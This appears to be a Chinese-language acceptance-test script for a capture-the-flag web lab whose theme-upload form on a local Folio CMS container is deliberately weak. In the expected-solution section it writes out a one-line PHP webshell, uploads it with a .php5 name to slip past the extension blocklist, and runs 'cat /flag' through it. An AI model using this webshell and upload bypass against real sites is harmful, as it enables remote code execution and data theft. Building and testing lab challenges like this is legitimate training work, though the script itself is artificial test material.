#!/usr/bin/env bash
# 第 02 关验收
set -euo pipefail

HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
PORT="${LAB_PORT:-8082}"
BASE="http://127.0.0.1:${PORT}"
FLAG="${LAB_FLAG-}"
[ -n "$FLAG" ] || FLAG="flag{local_$(openssl rand -hex 16)}"
COMPOSE=(docker compose -f "$HERE/docker/docker-compose.yaml")
TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT

pass=0; failn=0
ok()  { pass=$((pass+1)); printf '  ok   %s\n' "$1"; }
bad() { failn=$((failn+1)); printf '  FAIL %s\n' "$1"; }
assert_contains() { case "$1" in *"$2"*) ok "$3";; *) bad "$3（期望包含：$2）";; esac; }
assert_not_contains() { case "$1" in *"$2"*) bad "$3（不应包含：$2）";; *) ok "$3";; esac; }

up()   { LAB_PORT="$PORT" LAB_FLAG="$FLAG" "${COMPOSE[@]}" up -d --build --quiet-pull >/dev/null 2>&1; }
down() { "${COMPOSE[@]}" down -v >/dev/null 2>&1 || true; }
wait_up() {
  for _ in $(seq 1 40); do
    curl -fsS --max-time 2 "$BASE/healthz.php" >/dev/null 2>&1 && return 0
    sleep 0.5
  done
  echo "FAIL: 容器 30 秒内未就绪" >&2; exit 1
}

echo "== 第 02 关 · Folio CMS 主题市场 =="
down; up; wait_up

printf '\n[1] 正常业务\n'
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "theme_name=Folio Noir" -F "preview=@$HERE/src/seed/noir-preview.png" "$BASE/theme-submit.php")
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "theme_name=Folio Noir" -F "preview=@$HERE/src/seed/noir-preview.png" "$BASE/theme-submit.php")
[ "$code" = "302" ] && ok "合法预览图提交返回 302" || bad "合法预览图提交返回 $code"
assert_contains "$redir" "submitted=noir-preview.png" "跳回主题页并带上投稿提示"
page=$(curl -sS "$BASE/themes.php")
assert_contains "$page" "noir-preview.png" "投稿列表出现文件"
assert_contains "$(curl -sS -o /dev/null -w '%{content_type}' "$BASE/uploads/themes/noir-preview.png")" "image/png" "预览图可访问"
assert_contains "$page" "已安装主题" "主题页保留已安装主题区块"
assert_contains "$page" "主题市场" "主题页保留市场区块"

printf '\n[2] 预期解\n'
cat > "$TMP/shell.php5" <<'PHP'
<?php echo "RCE:" . shell_exec($_REQUEST['c'] ?? 'id'); ?>
PHP
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "theme_name=Folio Noir" -F "preview=@$TMP/shell.php5;filename=preview.php5" "$BASE/theme-submit.php")
[ "$code" = "302" ] && ok "以 .php5 命名的文件被接受（302）" || bad "以 .php5 命名的文件返回 $code"
assert_contains "$(curl -sS "$BASE/themes.php")" "preview.php5" "投稿列表出现该文件"
out=$(curl -sS "$BASE/uploads/themes/preview.php5?c=cat%20/flag")
assert_contains "$out" "$FLAG" "该文件被解释执行并读到 flag"

printf '\n[3] 反例\n'
code=$(curl -sS -o /dev/null -w '%{http_code}' -F "preview=@$TMP/shell.php5;filename=blocked.php" "$BASE/theme-submit.php")
redir=$(curl -sS -o /dev/null -w '%{redirect_url}' -F "preview=@$TMP/shell.php5;filename=blocked.php" "$BASE/theme-submit.php")
[ "$code" = "302" ] && assert_contains "$redir" "error=ext" "被列入清单的扩展名遭拒绝" || bad "反例返回 $code"
[ "$(curl -sS -o /dev/null -w '%{http_code}' "$BASE/uploads/themes/blocked.php")" = "404" ] && ok "被拒绝文件未落盘" || bad "被拒绝文件仍可访问"

printf '\n[4] 无剧透\n'
SPOIL='CVE-|漏洞|绕过|bypass|webshell|payload|exploit|WAF|flag{'
for page in / /themes.php /theme-submit.php; do
  hits=$(curl -sS "$BASE$page" 2>/dev/null | grep -Eo "$SPOIL" | sort -u | tr '\n' ' ' || true)
  if [ -z "$hits" ]; then ok "$page 无机制关键词"; else bad "$page 命中：$hits"; fi
done
notice=$(curl -sS "$BASE/themes.php?error=ext" | grep -o '该文件类型不允许[^<]*' | head -1 || true)
assert_not_contains "$notice" "php5" "错误提示不提具体扩展名"
assert_not_contains "$notice" "黑名单" "错误提示不提过滤实现"
assert_contains "$notice" "该文件类型不允许" "错误提示存在且为产品口吻"

printf '\n[5] 重置\n'
down; up; wait_up
curl -sS -o /dev/null -F "preview=@$TMP/shell.php5;filename=again.php5" "$BASE/theme-submit.php"
assert_contains "$(curl -sS "$BASE/uploads/themes/again.php5?c=cat%20/flag")" "$FLAG" "重置后同一路径仍然成立"

printf '\n结果：%d 项通过，%d 项失败\n' "$pass" "$failn"
[ "$failn" -eq 0 ]
